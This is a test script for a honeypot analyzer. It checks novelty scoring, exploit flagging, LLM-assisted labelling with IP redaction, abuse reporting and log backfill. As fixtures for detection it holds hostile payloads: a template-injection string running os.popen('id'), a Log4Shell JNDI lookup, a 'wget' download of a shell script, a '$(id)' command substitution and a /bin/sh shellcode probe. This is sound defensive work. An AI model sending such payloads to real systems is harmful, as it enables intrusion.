#!/usr/bin/env python3
"""Self-check of the scoring (no network): python3 test_analyzer.py"""
import random

from analyzer import THRESHOLD, features, flags, normalize, score

random.seed(1)
PATHS = ["/", "/.env", "/wp-login.php", "/admin/config.php", "/cgi-bin/luci", "/.git/config", "/robots.txt",
         "/manager/html", "/phpmyadmin/index.php", "/api/v1/status", "/login", "/actuator/health"]
UAS = ["Mozilla/5.0 zgrab/0.x", "curl/8.1.2", "python-requests/2.31", "masscan/1.3"]


def req(path, ua=None, body="", method="GET"):
    return (f"{method} {path} HTTP/1.1\r\nHost: {random.randint(1, 250)}.{random.randint(1, 250)}.3.4\r\n"
            f"User-Agent: {ua or random.choice(UAS)}\r\nAccept: */*\r\n\r\n{body}")


seen = [req(p) for p in PATHS for _ in range(5)] + ["SSH-2.0-libssh_0.9.6\r\n", "\x03\x00\x00\x13\x0e\xe0\x00\x00"]
known_t = sorted({normalize(t) for t in seen})
known_f = [features(t, 80) for t in seen]


def novelty(text, port=80):
    return score(known_t, known_f, [normalize(text)], [features(text, port)])[0][0]


# Same request from another scanner/IP is not novel.
assert novelty(req("/.env", ua="SomeOtherBot/9")) < 0.1
# A known path with different numbers is not novel.
assert novelty(req("/api/v2/status")) < THRESHOLD
# An unseen exploit-shaped request is.
exploit = req("/vendor/widget/render", body='{"tpl":"{{ self.__init__.__globals__.os.popen(\'id\') }}"}', method="POST")
assert novelty(exploit) >= THRESHOLD, novelty(exploit)
assert "template" in flags(exploit)
# An exploit hidden in an otherwise routine header is kept and scored.
assert novelty(req("/", ua="${jndi:ldap://203.0.113.9/a}")) >= THRESHOLD
assert flags("x; wget http://1.2.3.4/a.sh") == ["shell"]
# Unknown binary protocol.
assert novelty("\x7fZQ\x01\x00\x00\x10AUTHBYPASS\x00\x90\x90\x90\x90\x90\x90\x90\x90\x90/bin/sh", 47111) >= THRESHOLD
# Near-identical variants land in one cluster.
_, _, cl = score(known_t, known_f, [normalize(exploit), normalize(exploit.replace("id", "whoami")), "ZZZ unrelated qqq"],
                 [features(exploit, 80)] * 3)
assert cl[0] == cl[1] != cl[2]
# Scanner randomness must collapse to one template, or every probe is "novel" forever (real samples).
def same(a, b):
    assert normalize(a) == normalize(b), (normalize(a), normalize(b))
same(req("/c/SXtZe9acT286rdDxJPSxa-zdX5ntBXCDwM6jXQ2kLSi1cuS_yeoyu-wfnfLp-OGJcYGNoILFdpflExwFpRN3EYWg"),
     req("/c/-UlcWBj_iSPr5coJlqVHm73A5czU0VZYcjqji2V8zNqrXdYEXXVU8Wy9LlhYMIQ9WcrV6f8J42Auc_u8MyWehPNj32rfkp"))  # base64url
same(req("/uaggz050mv"), req("/hsd7_hax22se9"))  # canary paths
same(req("/", method="ZYQC"), req("/", method="DFQE"))
tunnel = "CONNECT 51.222.140.50:7000 HTTP/1.1\r\nProxy-Connection: Keep-Alive\r\n\r\n\x00\x8d"
same(tunnel + "".join(chr(random.randrange(256)) for _ in range(141)), tunnel + "".join(chr(random.randrange(256)) for _ in range(139)))
# ...without flattening what an exploit is made of.
assert "<RAND>" not in normalize(req("/x", body="A" * 300 + "\x90" * 64 + "/bin/sh", method="POST"))
assert normalize(req("/owa/auth/logon.aspx")) != normalize(req("/global-protect/login.esp"))
assert novelty(exploit) >= THRESHOLD and novelty(req("/", ua="${jndi:ldap://203.0.113.9/a}")) >= THRESHOLD
# Only corroborated candidates alert; random bytes must not corroborate by matching a flag by chance.
from analyzer import reasons
assert reasons([], 1, 2) == [] and reasons(["shell"], 1, 1) == ["shell"]
assert reasons([], 2, 3) == ["multi_sensor", "multi_source"]
for _ in range(200):
    assert not flags(tunnel + "".join(chr(random.randrange(256)) for _ in range(300)))
assert flags(tunnel + "x; wget http://1.2.3.4/a.sh") == ["shell"]
assert not flags("\x16\x03\x01$(9I\x06\x92") and not flags("\x0b${\xb9\x85\x00:") and flags("a=$(id)") == ["shell"]
# LLM labelling: sensor address never leaves, only a well-formed answer is accepted, and it can only add an alert.
import json

import analyzer
from analyzer import label, llm_parse, llm_request
cand = lambda: {"hash": "h", "ports": [80], "flags": [], "ids_signatures": [], "count": 1, "ips": ["8.8.8.8"], "sensors": ["s1"],
                "reasons": ["shell"], "verdict": "", "summary": "", "sample": "GET / HTTP/1.1\r\nHost: 49.13.167.36:80\r\n\r\n"}
sent = json.dumps(llm_request(cand()))
assert "49.13.167.36" not in sent and "8.8.8.8" not in sent and "s1" not in sent and "<IP>" in sent
answer = lambda content: json.dumps({"choices": [{"message": {"content": content}}]})
assert llm_parse(answer('{"verdict": "scanner", "summary": "x"}')) == ("scanner", "x")
for bad in ('{"verdict": "benign", "summary": "x"}', '{"verdict": "scanner"}', "not json", None):
    try:
        llm_parse(answer(bad))
        raise AssertionError(bad)
    except (ValueError, KeyError, TypeError):
        pass
posts = []
def post(body):
    posts.append(body["model"])
    return answer(None if body["model"] == analyzer.LLM_MODEL else '{"verdict": "commodity", "summary": "dropper"}')
analyzer.llm_post = post
assert analyzer.llm_label(cand()) == ("commodity", "dropper") and posts == [analyzer.LLM_MODEL, analyzer.LLM_FALLBACK]  # declined -> fallback
analyzer.LLM_FALLBACK = "none"
assert analyzer.llm_label(cand()) == ("declined", "")
analyzer.LLM_KEY, replies = "k", iter([("commodity", "a"), ValueError("declined"), ("interesting", "c"), OSError("down"), ("scanner", "never")])
def fake(c):
    r = next(replies)
    if isinstance(r, Exception):
        raise r
    return r
analyzer.llm_label = fake
cs = [cand() for _ in range(5)]
cs[0]["reasons"] = ["shell", "multi_source"]
label(cs)
assert [(c["verdict"], c["reasons"]) for c in cs] == [("commodity", []), ("", ["shell"]), ("interesting", ["shell", "llm"]),
                                                      ("", ["shell"]), ("", ["shell"])], cs
analyzer.LLM_KEY = ""
label(cs[:1])  # off: no call (the iterator would hand out "scanner")
assert cs[0]["verdict"] == "commodity"
print("ok llm")
print("ok")
from analyzer import KNOWN_SIG
assert KNOWN_SIG.search("ET EXPLOIT Apache log4j RCE Attempt (http ldap) (CVE-2021-44228)")
assert KNOWN_SIG.search("ET HUNTING Possible Apache log4j RCE Attempt - Any Protocol TCP (CVE-2021-44228)")
assert not KNOWN_SIG.search("ET HUNTING curl User-Agent to Dotted Quad")
assert not KNOWN_SIG.search("ET WEB_SERVER WebShell Generic - wget http - POST")
print("ok sigs")

import ipaddress

from analyzer import abuse_reports, new_activity


def act(**kw):
    return {**new_activity(), "last": 1, **kw}


reports = abuse_reports({
    "8.8.8.8": act(logins=3, commands=1, ssh=True),
    "1.1.1.1": act(ports={8080}, flags={"sqli"}, http=True),
    "9.9.9.9": act(ports={47111}),
    "9.9.9.10": act(ssh=True),              # connected, did nothing: not reported
    "10.0.0.5": act(logins=9),              # private
    "198.51.100.7": act(logins=9),          # documentation range, not global
    "4.4.4.4": act(logins=9),               # excluded (our own scanner)
    None: act(logins=1), "junk": act(logins=1),
}, exclude=[ipaddress.ip_network("4.4.4.0/24")])
assert [(ip, cats) for ip, cats, _, _ in reports] == [("1.1.1.1", "15,16,21"), ("8.8.8.8", "15,18,22"), ("9.9.9.9", "14")], reports
assert reports[1][2] == "Honeypot: 3 login attempts; 1 shell commands", reports[1][2]
assert reports[0][2] == "Honeypot: payload to tcp/8080 (sqli)", reports[0][2]
print("ok abuse")

# A pass over a backlog: small pages that lose nothing, at most an hour per pass, then back to following real time.
import base64
import urllib.parse

from analyzer import LAG_NS, MAX_PASS_NS, NS, PAGE, open_db, run_once
assert PAGE * 88_000 < 32 << 20  # a page of the largest lines fits Loki's gRPC limit (hub/loki.yaml)
now = 10**18
event = json.dumps({"src_ip": "8.8.8.8", "dst_port": 80, "bytes": 1, "data": base64.b64encode(b"x").decode()})
events = [now - 3 * MAX_PASS_NS + i * NS for i in range(2 * PAGE + 5)]
queries, metrics = [], []


def fake_http(url, body=None):
    if body is not None:
        metrics.extend(m for r in body.get("resourceMetrics", []) for m in r["scopeMetrics"][0]["metrics"])
        return b""
    q = {k: v[0] for k, v in urllib.parse.parse_qs(urllib.parse.urlsplit(url).query).items()}
    lo, hi, n = int(q["start"]), int(q["end"]), int(q["limit"])
    queries.append((q["query"], lo, hi))
    hits = [] if "suricata" in q["query"] else [[str(t), event] for t in events if lo <= t < hi][:n]
    return json.dumps({"data": {"result": [{"stream": {"honeypot": "catchall", "sensor": "s1"}, "values": hits}]}}).encode()


analyzer.http = fake_http
db = open_db(":memory:")
db.execute("insert into meta values ('started', 0), ('last', ?)", (events[0],))
last = lambda: db.execute("select v from meta where k = 'last'").fetchone()[0]
run_once(db, now)
assert last() == events[0] + MAX_PASS_NS
assert queries[0][1:] == (events[0] - 300 * NS, last() + LAG_NS), queries[0]  # IDS alerts for the same hour, not up to now
assert len(queries) == 4 and max(hi for _, _, hi in queries[1:]) == last()
assert [m["gauge"]["dataPoints"][0]["asDouble"] for m in metrics if m["name"] == "honeypot_analyzer_events"] == [len(events)]
run_once(db, now)
run_once(db, now)
assert last() == now - LAG_NS
print("ok backlog")
